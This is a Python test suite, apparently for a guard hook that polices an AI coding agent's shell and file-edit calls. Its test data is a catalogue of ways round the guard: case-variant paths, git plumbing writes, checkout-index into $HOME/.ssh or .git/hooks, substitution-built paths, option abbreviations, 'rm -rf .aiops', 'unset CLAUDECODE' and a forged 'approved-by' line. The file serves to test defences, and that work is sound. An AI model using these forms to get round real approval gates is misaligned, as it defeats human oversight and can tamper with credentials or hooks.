    def test_shell_targets_fold(self):
        self.to_execution()
        for cmd, rid in (
            ("rm -rf .AIOPS", "G-ART-05"),
            ("rm -rf .Aiops/0001-demo", "G-ART-05"),
            ("echo x > .AIOPS/config.json", "G-ART-05"),
            ("echo x > .GitHub/workflows/aiops-gates.yml", "G-FILE-01"),
            ("echo x > .Claude/settings.json", "G-FILE-01"),
            ("echo x > .GIT/config", "G-TOOL-03"),
            ("git checkout -- .GitHub/workflows/deploy.yml", "G-FILE-03"),
        ):
            with self.subTest(cmd=cmd):
                self.assertRule(self.bash(cmd), rid)
        wf = self.root / ".GitHub" / "workflows" / "aiops-gates.yml"  # a real upper-case tree, tracked (Linux)
        wf.parent.mkdir(parents=True)
        wf.write_text("on: pull_request\n")
        git(self.root, "add", "-f", ".GitHub")
        git(self.root, "commit", "-qm", "upper-case workflows")
        with self.subTest(cmd="rm -rf .GitHub"):
            self.assertRule(self.bash("rm -rf .GitHub"), "G-FILE-05")
        lower, upper = self.bash("rm -rf .aiops"), self.bash("rm -rf .AIOPS")
        self.assertEqual(upper.stderr.replace(".AIOPS", ".aiops"), lower.stderr)  # the lower-case form's message

    def test_edit_write_fold(self):
        self.to_execution()
        self.assertRule(self.write_tool(".AIOPS/config.json", "{}\n"), "G-ART-01")
        r = self.write_tool(".Aiops/0001-csv-export/plan.md")
        self.assertRule(r, "G-ART-01")
        self.assertIn("case variant", r.stderr)
        r = self.write_tool(".aiops/0001-csv-export/notes.md")
        self.assertEqual(r.returncode, 0, r.stderr)  # the literal .aiops/ exemption
        self.assert_case_variants()  # state 4
        plan = (self.d / "plan.md").read_text()
        forged = re.sub(r"(?m)^approved-by: .*$", "approved-by: Someone Else <x@example.com>", plan)
        self.assertNotEqual(forged, plan)
        r = self.write_tool(".aiops/0001-csv-export/plan.md", forged)
        self.assertRule(r, "G-GATE-04")  # pin: the lower-case path keeps the artifact checks
        with (self.d / "intent.md").open("a") as f:
            f.write("\nEdited after approval.\n")  # the intent gate closes: state 1
        self.assert_case_variants()

    def edit_tool(self, rel, old="a", new="b"):
        return self.hook("pre-edit", self.hook_input("Edit", file_path=str(self.root / rel), old_string=old,
                                                      new_string=new))  # fmt: skip

    def assert_case_variants(self):
        """0026 S12 (H-2): a case variant of an artifact or intent folder under a lower-case `.aiops/` is G-ART-01."""
        for r, what in (
            (self.write_tool(".aiops/0001-csv-export/PLAN.md"), "PLAN.md"),
            (self.write_tool(".aiops/0001-csv-export/Spec.md"), "Spec.md"),
            (self.write_tool(".aiops/0001-CSV-EXPORT/plan.md"), "0001-CSV-EXPORT"),
            (self.edit_tool(".aiops/0001-Csv-Export/intent.md"), "0001-Csv-Export"),
        ):
            with self.subTest(path=what):
                self.assertRule(r, "G-ART-01")
                self.assertIn("case variant", r.stderr)
        r = self.write_tool(".aiops/0001-csv-export/notes.md")
        self.assertEqual(r.returncode, 0, r.stderr)  # pin: a non-artifact file keeps today's decision

    def test_exemptions_stay_literal(self):
        (self.root / ".aiops" / "config" / "readonly-exempt").write_text("docs/* docs are prose\n")  # state 1
        self.assertEqual(self.write_tool("docs/x.py").returncode, 0)
        self.assertRule(self.write_tool("DOCS/x.py"), "G-LOCK-01")
        self.assertRule(self.bash("echo x > DOCS/x.py"), "G-LOCK-02")
        self.assertEqual(self.bash("git add .AIOPS/x.py").returncode, 2)  # the .aiops/ exemption is literal too

    def test_glob_hit_ci(self):
        from sdlc_engine import guards, machine

        hit = machine.glob_hit_ci
        self.assertEqual(hit(".env", [(".env*", "a"), (".ENV", "b")]), (".env*", "a"))  # the first literal hit
        self.assertEqual(hit(".ENV", [(".env*", "secrets")]), (".env*", "secrets"))
        self.assertEqual(hit("docs/x", [("Docs/*", "")]), ("Docs/*", ""))
        self.assertEqual(hit("K.txt", [("k.txt", "")]), ("k.txt", ""))  # the Kelvin sign casefolds to k
        self.assertEqual(hit("A", [("[!a-z]*", "")]), ("[!a-z]*", ""))  # the literal match a fold would lose
        self.assertIsNone(hit("src/app.py", [(".env*", ""), ("Docs/*", "")]))
        (self.root / ".aiops" / "config" / "readonly-exempt").write_text("docs/* docs are prose\n")
        self.assertEqual(guards._code_paths(self.root, ["DOCS/x.py", "docs/x.py"]), ["DOCS/x.py"])

    def test_tracked_under_icase(self):

        from sdlc_engine import guards

        for rel in (".github/workflows/aiops-gates.yml", ".github/workflows/ci.yml"):
            (self.root / rel).parent.mkdir(parents=True, exist_ok=True)
            (self.root / rel).write_text("x\n")
        git(self.root, "add", "-f", ".github")
        git(self.root, "commit", "-qm", "workflows")
        real, calls = guards._git_bounded, []

        def counted(*a, **k):
            calls.append(a)
            return real(*a, **k)

        with patch_guards("_git_bounded", counted):
            out = guards._tracked_under(self.root, [".GITHUB", "src"])
        self.assertEqual(
            sorted(out[".GITHUB"]), [".github/workflows/aiops-gates.yml", ".github/workflows/ci.yml"]
        )
        self.assertEqual(out["src"], ["src/app.py"])
        self.assertEqual(len(calls), 1, calls)

    def test_agent_blocked_folds(self):
        from sdlc_engine import cli

        self.to_execution()  # the read-only lock is off: only the lists decide
        self.assertTrue(cli._agent_blocked(self.root, ".Claude/settings.json"))
        self.assertTrue(cli._agent_blocked(self.root, ".ENV"))
        self.assertFalse(cli._agent_blocked(self.root, "src/app.py"))


class Plumbing(Incoming):
    """0026 S6 (R-1, AC-1): git plumbing (`update-index`, `checkout-index`, `read-tree -u`, `hash-object -w`) is judged
    like the porcelain it bypasses: `.aiops/` and engine state are G-ART-08, a protected path G-FILE-03, code under the
    read-only lock G-LOCK-03; forms whose paths come from input, or that write the whole index or tree, are refused
    fail-closed (G-ART-08); the read-only forms pass. State 4 unless named."""

    test_archives = test_stash = test_merge_rebase_cherry_pick = test_pull = None

    def setUp(self):
        super().setUp()
        self.sha = git(self.root, "hash-object", "src/app.py")
        self.commit_on("other", ".aiops/config.json", '{"approval_key_policy": "any", "x": 1}\n')

    def assertAllowed(self, cmd):
        r = self.bash(cmd)
        self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")

    def test_blocked_state_4(self):
        for cmd, rid in (
            (f"git update-index --add --cacheinfo 100644,{self.sha},.aiops/config/readonly-exempt", "G-ART-08"),
            (f"git update-index --add --cacheinfo 100644,{self.sha},.github/workflows/aiops-gates.yml", "G-FILE-03"),
            ("git checkout-index -f -- .aiops/config/readonly-exempt", "G-ART-08"),
            ("git checkout-index -a -f", "G-ART-08"),
            ("git read-tree -u -m HEAD~1", "G-ART-08"),
            ("git hash-object -w .aiops/config.json", "G-ART-08"),
        ):
            with self.subTest(cmd=cmd):
                r = self.bash(cmd)
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn(f"[{rid}]", r.stderr)
                self.assertIn("Procedure:", r.stderr)
                self.assertIn(f"sdlc why {rid}", r.stderr)
        self.assertIn("stage or write", self.bash("git hash-object -w .aiops/config.json").stderr)
        self.assertIn("can't name", self.bash("git checkout-index -a -f").stderr)

    def test_read_only_forms_pass(self):
        for cmd in (
            "git hash-object src/app.py",
            "git update-index --refresh",
            "git update-index --really-refresh",
            "git read-tree HEAD",
            "git ls-files",
            "git cat-file -p HEAD",
            "git update-index --add src/app.py",
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)

    def test_substitution_in_a_path_word(self):
        """0026 S24 (R3-4): the tokenizer cuts a word at `$(`, so a plumbing path built by a substitution is opaque
        (G-ART-08), as is a backtick one; the `$s` form stays blocked by its path; the read-only forms and everyday git
        pass."""
        for cmd, opaque in (
            ("git update-index --add --cacheinfo 100644,$(git hash-object -w src/app.py),.aiops/config.json", True),
            ("git update-index --add --cacheinfo 100644 $(git hash-object -w src/app.py) .aiops/config.json", True),
            ("git checkout-index -f --prefix=$(echo .aiops)/ src/app.py", True),
            ("git hash-object -w $(echo .aiops/config.json)", True),
            (
                "s=$(git hash-object -w src/app.py); git update-index --add --cacheinfo 100644,$s,.aiops/config.json",
                False,
            ),
            ("git update-index --add --cacheinfo 100644,`git hash-object -w src/app.py`,.aiops/config.json", True),
        ):
            with self.subTest(cmd=cmd):
                r = self.bash(cmd)
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn("[G-ART-08]", r.stderr)
                self.assertIn("Procedure:", r.stderr)
                if opaque:
                    self.assertIn("a path built by a substitution can't be inspected", r.stderr)
                    self.assertIn("name the path literally", r.stderr)
        for cmd in (
            "git update-index --refresh",
            "git hash-object src/app.py",
            "git log $(git merge-base HEAD other)..HEAD",
            'git commit --allow-empty -m "$(echo msg)"',
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)

    def test_opaque_and_bypass_forms(self):
        (self.root / "f").write_text("src/app.py\n")
        for cmd, rid in (
            ("git update-index --index-info < f", "G-ART-08"),
            ("git ls-files | git update-index --stdin", "G-ART-08"),
            ("git checkout-index --stdin < f", "G-ART-08"),
            ("git hash-object -w --stdin-paths < f", "G-ART-08"),
            ("git checkout-index -fa", "G-ART-08"),
            ("git read-tree --reset -u HEAD", "G-ART-08"),
            ("git update-index -g", "G-ART-08"),
            (f"git update-index --cacheinfo 100644 {self.sha} .aiops/config.json", "G-ART-08"),
            (f"git update-index --cacheinfo=100644,{self.sha},.aiops/config.json", "G-ART-08"),
            ("git update-index --remove -- .aiops/config.json", "G-ART-08"),
            ("git checkout-index -f --prefix=.git/hooks/ pre-commit", "G-FILE-03"),
            (f"git -c alias.ui=update-index ui --add --cacheinfo 100644,{self.sha},.claude/settings.json", "G-FILE-03"),
            ("git -c alias.sw=switch sw other", "G-FILE-06"),
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd, rid)
        self.assertAllowed("git -c alias.ui=update-index ui --refresh")
        self.assertAllowed(f"git update-index --index-version 4 --cacheinfo 100644,{self.sha},src/app.py")
        # 0026 S13 (H-3): a prefix outside the repo is judged like a shell write target there (a fake home)
        home = self.fake_home()
        for cmd, rid in self.PREFIX_OUTSIDE:
            cmd = cmd.format(plugin=ROOT)
            with self.subTest(cmd=cmd):
                r = self.hook(
                    "pre-bash",
                    self.hook_input("Bash", command=cmd),
                    env={"CLAUDE_PROJECT_DIR": str(self.root), "HOME": str(home)},
                )
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn(f"[{rid}]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)
        for cmd in ("git checkout-index -f --prefix=../elsewhere/ src/app.py", "cp src/app.py ../elsewhere/"):
            with self.subTest(cmd=cmd):
                r = self.hook(
                    "pre-bash",
                    self.hook_input("Bash", command=cmd),
                    env={"CLAUDE_PROJECT_DIR": str(self.root), "HOME": str(home)},
                )
                self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")

    # 0026 S13 (H-3): `checkout-index --prefix` outside the repo; `{plugin}` is the installed plugin's directory.
    # 0026 S18 (N-6): with `-a`/`--all`/`--stdin` nothing is named, so the prefix directory itself is judged.
    PREFIX_OUTSIDE = (
        ("git checkout-index -f --prefix=$HOME/.ssh/ src/app.py", "G-SEC-01"),
        ("git checkout-index -f --prefix=$HOME/bin/ src/app.py", "G-TOOL-04"),
        ("git checkout-index -f --prefix={plugin}/ src/app.py", "G-TOOL-02"),
        ("git checkout-index -a -f --prefix=$HOME/.ssh/", "G-SEC-01"),
        ("git checkout-index -fa --prefix=$HOME/bin/", "G-TOOL-04"),
        ("git checkout-index --all --prefix={plugin}/", "G-TOOL-02"),
        ("git ls-files | git checkout-index --stdin --prefix=$HOME/bin/", "G-TOOL-04"),
        # 0026 S19 (N-5): an abbreviated --prefix is read as the full spelling
        ("git checkout-index -f --pre=$HOME/.ssh/ src/app.py", "G-SEC-01"),
        ("git checkout-index -f --pre $HOME/bin/ src/app.py", "G-TOOL-04"),
        ("git checkout-index --al --pref=$HOME/.ssh/", "G-SEC-01"),
    )

    def test_abbreviated_options(self):
        """0026 S19 (review round 2 N-5): git accepts any unique prefix of a long option (gitcli(7)), so an
        abbreviation is judged as its full spelling; an ambiguous prefix of a value-taking or input-reading option
        is refused (`--pre=$HOME/...` is in PREFIX_OUTSIDE, run in both repos)."""
        (self.root / "f").write_text("src/app.py\n")
        for cmd, rid in (
            (f"git update-index --add --cachei=100644,{self.sha},.aiops/config.json", "G-ART-08"),
            (f"git update-index --add --cachei 100644,{self.sha},.aiops/config.json", "G-ART-08"),
            (f"git update-index --ad --cacheinf 100644 {self.sha} .aiops/config.json", "G-ART-08"),
            ("git update-index --index-i < f", "G-ART-08"),
            ("git update-index --stdi < f", "G-ART-08"),
            ("git update-index --ag", "G-ART-08"),
            ("git checkout-index --al -f", "G-ART-08"),
            ("git checkout-index -f --stdi < f", "G-ART-08"),
            ("git checkout-index -f --pre=.git/hooks/ pre-commit", "G-FILE-03"),
            ("git hash-object -w --stdin-p < f", "G-ART-08"),
            ("git update-ref --std < f", "G-FILE-06"),
            ("git update-index --in < f", "G-ART-08"),  # --index-info or --index-version: ambiguous
            ("git hash-object -w --std < f", "G-ART-08"),  # --stdin or --stdin-paths: ambiguous
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd, rid)
        r = self.bash("git update-index --in < f")
        self.assertIn("can't tell which option `--in`", r.stderr)
        self.assertIn("Procedure:", r.stderr)
        for cmd in (
            "git update-index --refr",
            "git update-index --really-r",
            "git hash-object --stdin-p < f",  # no -w: reads only
            "git update-index --xyz",  # prefixes no option: left as it is, git rejects it
            "git update-index --index-v 4 --add src/app.py",
            "git update-ref -m --std refs/heads/scratch other",  # a value, not an option
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)

    def test_paths_from_a_subdirectory(self):
        """0026 S18 (N-4): git reads `--cacheinfo` paths from the work-tree top, and `checkout-index` writes
        `<top>/<prefix><index path>` (its names read from git's directory), whatever directory git runs in."""
        (self.root / "config.json").write_text('{"approval_key_policy": "any"}\n')
        git(self.root, "add", "config.json")
        git(self.root, "commit", "-qm", "a top-level config")
        for cmd, rid in (
            ("cd src && git checkout-index -f --prefix=.aiops/ ../config.json", "G-ART-08"),
            (f"cd src && git update-index --add --cacheinfo 100644,{self.sha},.aiops/config.json", "G-ART-08"),
            (f"cd src && git update-index --add --cacheinfo 100644 {self.sha} .aiops/config.json", "G-ART-08"),
            (f"git -C src update-index --add --cacheinfo 100644,{self.sha},.github/workflows/aiops-gates.yml", "G-FILE-03"),
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd, rid)
        home = self.fake_home()
        env = {"CLAUDE_PROJECT_DIR": str(self.root), "HOME": str(home)}
        cmd = "git -C src checkout-index -f --prefix=$HOME/bin/ ../README.md"
        r = self.hook("pre-bash", self.hook_input("Bash", command=cmd), env=env)
        self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
        self.assertIn("[G-TOOL-04]", r.stderr)
        self.assertIn("Procedure:", r.stderr)
        self.assertAllowed("git -C src checkout-index -f --prefix=yy/ app.py")  # writes yy/src/app.py

    def fake_home(self):
        import shutil

        home = self.root.parent / f"{self.root.name}.home"
        self.addCleanup(shutil.rmtree, home, True)
        home.mkdir(exist_ok=True)
        return home

    def test_prefix_without_aiops(self):
        """0026 S13 (H-3): the same prefixes from a git repo without .aiops/, through hooks/engine.sh: the safety
        checks run in every repo."""
        import shutil
        import subprocess

        home = self.fake_home()
        plain = self.root.parent / f"{self.root.name}.plain"
        self.addCleanup(shutil.rmtree, plain, True)
        (plain / "src").mkdir(parents=True)
        (plain / "src" / "app.py").write_text("x = 1\n")
        git(plain, "init", "-q", "-b", "main")
        git(plain, "add", "-A")
        self.assertFalse((plain / ".aiops").exists())
        env = {**self.env, "CLAUDE_PROJECT_DIR": str(plain), "CLAUDE_PLUGIN_ROOT": str(ROOT), "HOME": str(home)}
        for cmd, rid in self.PREFIX_OUTSIDE:
            cmd = cmd.format(plugin=ROOT)
            with self.subTest(cmd=cmd):
                payload = {**self.hook_input("Bash", command=cmd), "cwd": str(plain)}
                r = subprocess.run(
                    [str(ROOT / "hooks" / "engine.sh"), "pre-bash"],
                    capture_output=True,
                    text=True,
                    input=json.dumps(payload),
                    env=env,
                    cwd=plain,
                )
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn(f"[{rid}]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)

    def test_lock(self):
        with (self.d / "intent.md").open("a") as f:
            f.write("\nEdited after approval.\n")  # the intent gate closes: state 1, code read-only
        for cmd in (
            "git update-index --add src/app.py",
            "git checkout-index -f -- src/app.py",
            "git hash-object -w src/app.py",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd, "G-LOCK-03")
        for cmd in ("git update-index --refresh", "git hash-object src/app.py"):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)


class CommandBound(RepoCase):
    """0025 S1 (R-2, AC-2): `engine.sh pre-bash` caps the raw command at 65,536 bytes, as received, before any
    tokenizing, in every repo; a command at the bound is decided as before."""

    NEWLINES = "echo x" + "\n" * 70000 + "y"  # 70,007 bytes raw, 7 once folded
    WIDE = "echo " + "é" * 32766  # 65,537 bytes in 32,771 characters
    AT = "echo " + "a" * 65531  # 65,536 bytes

    def run_cases(self):

        from sdlc_engine import guards

        env = {"CLAUDE_PROJECT_DIR": str(self.root)}
        for cmd in (self.NEWLINES, self.WIDE):
            with self.subTest(size=len(cmd.encode())):
                r = self.hook("pre-bash", self.hook_input("Bash", command=cmd), env=env)
                self.assertEqual(r.returncode, 2, r.stderr[:300])
                self.assertIn("[G-FAIL-05]", r.stderr)
                self.assertIn("65536 bytes", r.stderr)
        r = self.hook("pre-bash", self.hook_input("Bash", command=self.AT), env=env)
        self.assertEqual(r.returncode, 0, r.stderr[:300])
        self.assertEqual(guards.MAX_COMMAND_BYTES, 65536)
        with patch_guards("tokenize", side_effect=AssertionError("tokenized")):
            for cmd in (self.NEWLINES, self.WIDE):
                said = guards.check_bash(self.hook_input("Bash", command=cmd))
                self.assertIn("[G-FAIL-05]", said or "")

    def test_raw_cap_initialized(self):
        self.to_execution()
        self.run_cases()

    def test_raw_cap_uninitialized(self):
        import shutil

        shutil.rmtree(self.root / ".aiops")
        self.run_cases()

    def test_format_trailer_scan_needs_its_literal(self):
        """0025 S17 (CI on PR #47): FORMAT_TRAILER_RE cost 4.9 s of the at-cap command's 5 s (quadratic on one long
        word). Both its alternatives need the literal `AIOps-`, so a command without it never reaches the scan and is
        decided as before; one with it still blocks as G-GATE-06."""
        import shutil

        from sdlc_engine import guards

        class Stub:
            def search(self, _s):
                raise AssertionError("FORMAT_TRAILER_RE searched without `AIOps-`")

        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
        self.to_execution()
        for kind in ("initialized", "uninitialized"):
            if kind == "uninitialized":
                shutil.rmtree(self.root / ".aiops")
            for cmd in (self.AT, 'git commit -m "Approval x"', "ls"):
                with self.subTest(kind=kind, cmd=cmd[:30]):
                    before = guards.check_bash(self.hook_input("Bash", command=cmd)) if len(cmd) < 100 else None
                    with patch_guards("FORMAT_TRAILER_RE", Stub()):
                        said = guards.check_bash(self.hook_input("Bash", command=cmd))
                    self.assertNotIn("[G-FAIL-01]", said or "")
                    if before is not None:
                        self.assertEqual(said, before)
                    else:
                        self.assertIsNone(said)  # the at-cap command is allowed
        self.setUp()
        self.to_execution()
        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
        said = guards.check_bash(self.hook_input("Bash", command="printf 'AIOps-%s:' Approval | git commit -F -"))
        self.assertIn("[G-GATE-06]", said or "")

    def test_engine_sh_mentions_are_linear(self):
        """0025 S16 (review round 3, MEDIUM): each engine.sh mention no longer re-walks every earlier `cd`; the
        hook-feeding check grows linearly (a ratio, no absolute time), and more than 1,024 mentions block."""
        import shutil
        import tempfile
        import time

        from sdlc_engine import guards

        shutil.rmtree(self.root / ".aiops")
        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
        d = tempfile.mkdtemp(dir=str(self.root.parent))
        self.addCleanup(shutil.rmtree, d, True)
        from pathlib import Path

        (Path(d) / "engine.sh").write_text("#!/bin/sh\necho harmless\n")

        def cost(n):
            cmd = f"cd {d}; " * n + ". ./engine.sh; " * n + "true"
            best = None
            for _ in range(3):
                t = time.process_time()
                said = guards.check_bash(self.hook_input("Bash", command=cmd)) or ""
                el = time.process_time() - t
                best = el if best is None else min(best, el)
            return best, said

        sizes = [cost(n) for n in (250, 500, 1000)]
        self.assertEqual({said for _, said in sizes}, {""})
        for (a, _), (b, _) in zip(sizes, sizes[1:]):
            self.assertLess(b / max(a, 1e-3), 3.0, [round(t, 3) for t, _ in sizes])
        said = guards.check_bash(self.hook_input("Bash", command=f"cd {d}; " + ". ./engine.sh; " * 1025)) or ""
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("1,024 engine.sh mentions", said)

    def test_newline_fold_keeps_decisions(self):
        """0025 S12 (review round 1): S2's fold of a newline run to two changes no decision of the gate guard; the
        same commands with the run kept (the fold patched out) are decided the same way."""

        from sdlc_engine import guards

        self.to_execution()
        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
        cmds = (
            "unset\n\n\nCLAUDECODE", "bash\n\n\n\n./hooks/engine.sh prompt", "cat <<EOF\n\n\n\nx\nEOF",
            "cd src\n\n\n\nrm -rf .aiops", "echo a\n\n\n\n\nsdlc approve 0001 plan", "ls\n \n\t\n\nls",
            "env -i\n\n\nls", "x\n\n\n\nsdlc hook prompt",
        )  # fmt: skip
        blocked = 0
        for cmd in cmds:
            with self.subTest(cmd=cmd):
                folded = guards.check_bash(self.hook_input("Bash", command=cmd)) or ""
                with patch_guards("_fold_newline_run", lambda m: m.group()):
                    kept = guards.check_bash(self.hook_input("Bash", command=cmd)) or ""
                self.assertEqual(folded, kept)
                blocked += bool(folded)
        self.assertGreaterEqual(blocked, 3)  # the pin compares blocks, not only allows


class PatchBound(RepoCase):
    """0025 S12 (review round 1, MEDIUM): the gate guard reads a patch file within 1 MiB, refuses a header path over
    4,096 bytes or 256 components, and reads the call's deadline per strip level: a slow patch can no longer hold
    pre-bash past the hook timeout and let a second `git apply` into `.aiops/` through."""

    def setUp(self):
        super().setUp()
        self.to_execution()
        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)

    def decide(self, cmd):
        from sdlc_engine import guards

        return guards.check_bash(self.hook_input("Bash", command=cmd)) or ""

    def test_patch_file_cap(self):
        (self.root / "big.patch").write_text("--- a/src/app.py\n+++ b/src/app.py\n" + "+x\n" * 400000)
        (self.root / "ok.patch").write_text("--- a/src/app.py\n+++ b/src/app.py\n+x\n")
        for cmd in ("git apply big.patch", "patch -p1 -i big.patch", "git am big.patch"):
            with self.subTest(cmd=cmd):
                said = self.decide(cmd)
                self.assertIn("[G-FAIL-03]", said)
                self.assertIn("'big.patch'", said)
                self.assertIn("1 MiB", said)
        self.assertEqual(self.decide("git apply ok.patch"), "")

    def test_patch_header_path_cap(self):

        from helpers import LockWork
        from sdlc_engine import guards

        (self.root / "long.patch").write_text(f"--- a/{'x' * 250}/{'y' * 4000}\n+++ b/src/app.py\n")
        (self.root / "deep.patch").write_text(f"--- a/{'d/' * 300}f\n+++ b/src/app.py\n")
        for cmd in ("git apply long.patch", "git apply deep.patch"):
            with self.subTest(cmd=cmd):
                said = self.decide(cmd)
                self.assertIn("[G-FAIL-03]", said)
                self.assertIn("4,096 bytes or 256 components", said)
        (self.root / "many.patch").write_text("".join(f"--- a/src/f{i}.py\n+++ b/src/f{i}.py\n" for i in range(50)))
        real = guards._rel

        def slow(*a, **kw):  # each resolution costs a second on the fake clock
            now[0] += 1.0
            return real(*a, **kw)

        now, stack = LockWork.fake_clock()
        with stack, patch_guards("_rel", slow):
            said = self.decide("git apply many.patch")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("after 5 s", said)

    def test_patch_then_aiops(self):
        slow = "".join(f"--- a/{'/'.join(['x'] * 2000)}{i}\n+++ b/src/app.py\n" for i in range(30))
        (self.root / "slow.patch").write_text(slow)
        (self.root / "aiops.patch").write_text(
            "--- a/.aiops/0001-csv-export/plan.md\n+++ b/.aiops/0001-csv-export/plan.md\n"
        )
        got = ExpansionBound.decide_child(self, "git apply slow.patch; git apply aiops.patch")
        self.assertIsNotNone(got, "pre-bash still ran after 30 s")
        self.assertRegex(got[0], r"\[G-(FAIL-03|ART-06)\]")

    # 0025 S13 (review round 2, HIGH): a doubled variable makes each 4-byte `-d$b` a 32 KB path, whose resolution
    # took seconds (quadratic in its components); about a dozen held pre-bash past the hook timeout.
    B = "b=a/" + "; b=$b$b" * 14  # 32,768 bytes: under the substituted-word cap

    def test_amplified_option_values_block(self):
        (self.root / "x.patch").write_text("--- a/src/app.py\n+++ b/src/app.py\n")
        many = 60
        for opts in (
            "git apply " + " ".join(["-d$b"] * many) + " x.patch",
            "git apply " + " ".join(["--directory=$b"] * many) + " x.patch",
            "git apply " + " ".join(["-i$b"] * many),
            "git apply " + " ".join(["--input=$b"] * many),
            "patch -p1 " + " ".join(["-d$b"] * many) + " -i x.patch",
        ):
            with self.subTest(opts=opts[:40]):
                got = ExpansionBound.decide_child(self, f"{self.B}; {opts}; rm -rf .aiops")
                self.assertIsNotNone(got, "pre-bash still ran after 30 s")
                self.assertIn("[G-FAIL-03]", got[0])  # S14's per-segment substituted total may stop it first
                self.assertRegex(got[0], "4,096 bytes per path|65,536 bytes of substituted variables")
        for one in ("git apply -d$b x.patch", "git apply --input=$b", "patch -p1 -d$b -i x.patch"):
            with self.subTest(one=one):
                said = self.decide(f"{self.B}; {one}")
                self.assertIn("[G-FAIL-03]", said)
                self.assertIn("4,096 bytes per path", said)

    def test_option_values_read_the_deadline(self):

        from helpers import LockWork
        from sdlc_engine import guards

        (self.root / "one.patch").write_text("--- app.py\n+++ app.py\n")  # one strip level
        real = guards._rel

        def slow(*a, **kw):  # each resolution costs a second on the fake clock
            now[0] += 1.0
            return real(*a, **kw)

        now, stack = LockWork.fake_clock()
        with stack, patch_guards("_rel", slow):
            said = self.decide("git apply " + " ".join(f"-dd{i}" for i in range(50)) + " one.patch")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("after 5 s", said)

    def test_option_values_cap(self):
        (self.root / "x.patch").write_text("--- a/src/app.py\n+++ b/src/app.py\n")
        values = " ".join(f"-dd{i}" for i in range(1025))
        said = self.decide(f"git apply {values} x.patch")
        self.assertIn("[G-FAIL-03]", said)
        self.assertIn("1,024 patch option values", said)
        self.assertEqual(self.decide("git apply " + " ".join(["-dd0"] * 1025) + " x.patch"), "")  # duplicates once


class Watchdog(RepoCase):
    """0025 S15 (review round 3): a wall-clock watchdog over every pre-bash call (`WATCHDOG_SECONDS`, 10 s) blocks
    with G-FAIL-03 whatever loop runs, a handler that swallows `Exception` or a child process included, and restores
    the timer and handler it found; in the hook process a 12 s backstop ends what the signal can't reach. The cases
    patch the limit to 0.5 s and run in a child (30 s cap), so a missing watchdog can't hang the suite."""

    CHILD = r"""
import json, os, signal, subprocess, sys, time
sys.path.insert(0, sys.argv[1])
from sdlc_engine import guards
guards.bounds.WATCHDOG_SECONDS = 0.5
mode = sys.argv[2]

def hung(data, cmd):
    if mode == "loop":
        while True:
            pass
    if mode == "swallow":
        while True:
            try:
                while True:
                    pass
            except Exception:
                pass
    if mode == "subprocess":
        subprocess.run(["sleep", "30.4173"])
    return None

guards.bash._check_bash = hung
t = time.monotonic()
said = guards.check_bash({"tool_input": {"command": "ls"}, "cwd": sys.argv[3]}) or ""
print(json.dumps([said, time.monotonic() - t]))
"""

    def child(self, mode, code=None):
        import json
        import subprocess
        import sys

        try:
            r = subprocess.run(
                [sys.executable, "-c", code or self.CHILD, str(ROOT / "lib"), mode, str(self.root)],
                capture_output=True, text=True, timeout=30,
            )  # fmt: skip
        except subprocess.TimeoutExpired:
            return None
        if code:
            return r
        self.assertEqual(r.returncode, 0, r.stderr[-2000:])
        return json.loads(r.stdout)

    def test_hung_loop_blocks(self):
        import shutil

        for kind in ("initialized", "uninitialized"):
            if kind == "uninitialized":
                shutil.rmtree(self.root / ".aiops")
            with self.subTest(kind=kind):
                got = self.child("loop")
                self.assertIsNotNone(got, "check_bash still ran after 30 s")
                self.assertIn("[G-FAIL-03]", got[0])
                self.assertIn("0.5 s per call", got[0])
                self.assertLess(got[1], 3)

    def test_not_swallowed(self):
        got = self.child("swallow")
        self.assertIsNotNone(got, "an `except Exception` swallowed the watchdog")
        self.assertIn("[G-FAIL-03]", got[0])

    def test_subprocess_interrupted(self):
        got = self.child("subprocess")
        self.assertIsNotNone(got, "check_bash waited for its child")
        self.assertIn("[G-FAIL-03]", got[0])
        self.assertLess(got[1], 3)
        alive = []
        for pid in os.listdir("/proc") if os.path.isdir("/proc") else []:
            try:
                with open(f"/proc/{pid}/cmdline", "rb") as f:
                    if b"30.4173" in f.read():
                        alive.append(pid)
            except OSError:
                continue
        self.assertEqual(alive, [], "the child outlived the watchdog")

    def test_timer_and_handler_restored(self):
        import signal

        from sdlc_engine import guards

        self.assertEqual(guards.WATCHDOG_SECONDS, 10.0)
        self.to_execution()
        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
        fired = []

        def mine(*_a):
            fired.append(1)

        before = signal.signal(signal.SIGALRM, mine)
        try:
            for cmd in ("ls", "rm -rf .aiops"):
                with self.subTest(cmd=cmd):
                    guards.check_bash(self.hook_input("Bash", command=cmd))
                    self.assertEqual(signal.getitimer(signal.ITIMER_REAL), (0.0, 0.0))
                    self.assertIs(signal.getsignal(signal.SIGALRM), mine)
            signal.setitimer(signal.ITIMER_REAL, 50.0)  # a caller's own timer keeps its remaining time
            guards.check_bash(self.hook_input("Bash", command="ls"))
            left = signal.getitimer(signal.ITIMER_REAL)[0]
            self.assertTrue(40.0 < left <= 50.0, left)
